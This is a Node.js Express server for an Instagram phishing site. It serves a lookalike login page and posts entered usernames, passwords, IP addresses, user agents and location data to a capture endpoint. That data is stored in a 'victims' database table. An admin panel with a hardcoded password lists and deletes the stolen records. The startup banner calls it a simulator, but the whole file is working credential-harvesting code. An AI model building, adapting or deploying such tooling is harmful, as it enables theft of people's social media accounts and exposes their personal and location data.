const express = require('express');
const session = require('express-session');
const sqlite3 = require('sqlite3').verbose();
const path = require('path');
const fs = require('fs');

const app = express();
const PORT = 3000;

// Middleware
app.use(express.urlencoded({ extended: true }));
app.use(express.json());
app.use(express.static('public'));
app.use(session({
  secret: 'your-secret-key',
  resave: false,
  saveUninitialized: true
}));

// Create data directory
const dataDir = path.join(__dirname, 'data');
if (!fs.existsSync(dataDir)) fs.mkdirSync(dataDir);

// Database
const dbPath = path.join(dataDir, 'phishing.db');
const db = new sqlite3.Database(dbPath);

db.serialize(() => {
  db.run(`CREATE TABLE IF NOT EXISTS victims (
    id INTEGER PRIMARY KEY AUTOINCREMENT,
    username TEXT,
    password TEXT,
    ip_address TEXT,
    user_agent TEXT,
    latitude REAL,
    longitude REAL,
    city TEXT,
    country TEXT,
    created_at DATETIME DEFAULT CURRENT_TIMESTAMP
  )`);

  db.run(`CREATE TABLE IF NOT EXISTS admin_users (
    id INTEGER PRIMARY KEY AUTOINCREMENT,
    username TEXT,
    password TEXT
  )`);

  db.get(`SELECT * FROM admin_users WHERE username = 'admin'`, (err, row) => {
    if (!row) {
      db.run(`INSERT INTO admin_users (username, password) VALUES (?, ?)`, ['admin', '36545280']);
    }
  });
});

// ============ INSTAGRAM PAGE ============
app.get('/', (req, res) => {
  res.sendFile(path.join(__dirname, 'public', 'index.html'));
});

app.get('/trial', (req, res) => {
  res.sendFile(path.join(__dirname, 'public', 'index.html'));
});

// ============ CAPTURE CREDENTIALS (CLEAN API ENDPOINT) ============
app.post('/api/capture', (req, res) => {
  const { username, password, latitude, longitude, city, country } = req.body;
  const ip = req.headers['x-forwarded-for'] || req.socket.remoteAddress;
  const userAgent = req.headers['user-agent'];

  console.log('\n═══════════════════════════════════════════');
  console.log('📥 NEW CAPTURE:');
  console.log(`👤 Username: ${username}`);
  console.log(`🔑 Password: ${password}`);
  console.log(`🌐 IP: ${ip}`);
  console.log(`📍 Latitude: ${latitude || 'Not provided'}`);
  console.log(`📍 Longitude: ${longitude || 'Not provided'}`);
  console.log(`🏙️  City: ${city || 'Not provided'}`);
  console.log(`🌍 Country: ${country || 'Not provided'}`);
  console.log('═══════════════════════════════════════════\n');

  db.run(`INSERT INTO victims (username, password, ip_address, user_agent, latitude, longitude, city, country) 
          VALUES (?, ?, ?, ?, ?, ?, ?, ?)`,
    [username, password, ip, userAgent, latitude || null, longitude || null, city || null, country || null]
  );

  res.json({ success: true, message: "Captured" });
});

// ============ ADMIN PANEL ============
app.get('/admin/login', (req, res) => {
  res.send(`
    <!DOCTYPE html>
    <html>
    <head>
      <title>Admin Login</title>
      <style>
        body {
          font-family: Arial, sans-serif;
          background: linear-gradient(135deg, #667eea 0%, #764ba2 100%);
          min-height: 100vh;
          display: flex;
          justify-content: center;
          align-items: center;
        }
        .login-box {
          background: white;
          padding: 40px;
          border-radius: 10px;
          width: 350px;
          text-align: center;
        }
        input {
          width: 100%;
          padding: 12px;
          margin: 10px 0;
          border: 1px solid #ddd;
          border-radius: 5px;
        }
        button {
          width: 100%;
          padding: 12px;
          background: #667eea;
          color: white;
          border: none;
          border-radius: 5px;
          cursor: pointer;
        }
      </style>
    </head>
    <body>
      <div class="login-box">
        <h2>🔐 Admin Login</h2>
        ${req.query.error ? '<p style="color:red">Wrong password!</p>' : ''}
        <form method="POST" action="/admin/login">
          <input type="password" name="password" placeholder="Enter password" required>
          <button type="submit">Login</button>
        </form>
      </div>
    </body>
    </html>
  `);
});

app.post('/admin/login', (req, res) => {
  if (req.body.password === '36545280') {
    req.session.admin = true;
    res.redirect('/admin/dashboard');
  } else {
    res.redirect('/admin/login?error=1');
  }
});

app.get('/admin/dashboard', (req, res) => {
  if (!req.session.admin) return res.redirect('/admin/login');
  res.sendFile(path.join(__dirname, 'public', 'admin.html'));
});

app.get('/admin/logout', (req, res) => {
  req.session.destroy();
  res.redirect('/admin/login');
});

// API Endpoints
app.get('/api/admin/victims', (req, res) => {
  if (!req.session.admin) return res.status(401).json({ error: 'Unauthorized' });
  db.all(`SELECT * FROM victims ORDER BY id DESC`, (err, rows) => {
    res.json(rows || []);
  });
});

app.delete('/api/admin/victims/:id', (req, res) => {
  if (!req.session.admin) return res.status(401).json({ error: 'Unauthorized' });
  db.run(`DELETE FROM victims WHERE id = ?`, [req.params.id]);
  res.json({ success: true });
});

app.delete('/api/admin/victims', (req, res) => {
  if (!req.session.admin) return res.status(401).json({ error: 'Unauthorized' });
  db.run(`DELETE FROM victims`);
  res.json({ success: true });
});

app.listen(PORT, () => {
  console.log('\n═══════════════════════════════════════════');
  console.log('  ✅ Instagram Phishing Simulator Running');
  console.log('═══════════════════════════════════════════');
  console.log(`📱 Instagram Page: http://localhost:${PORT}`);
  console.log(`🔐 Admin Panel:    http://localhost:${PORT}/admin/login`);
  console.log(`🔑 Password:       36545280`);
  console.log('═══════════════════════════════════════════\n');
});
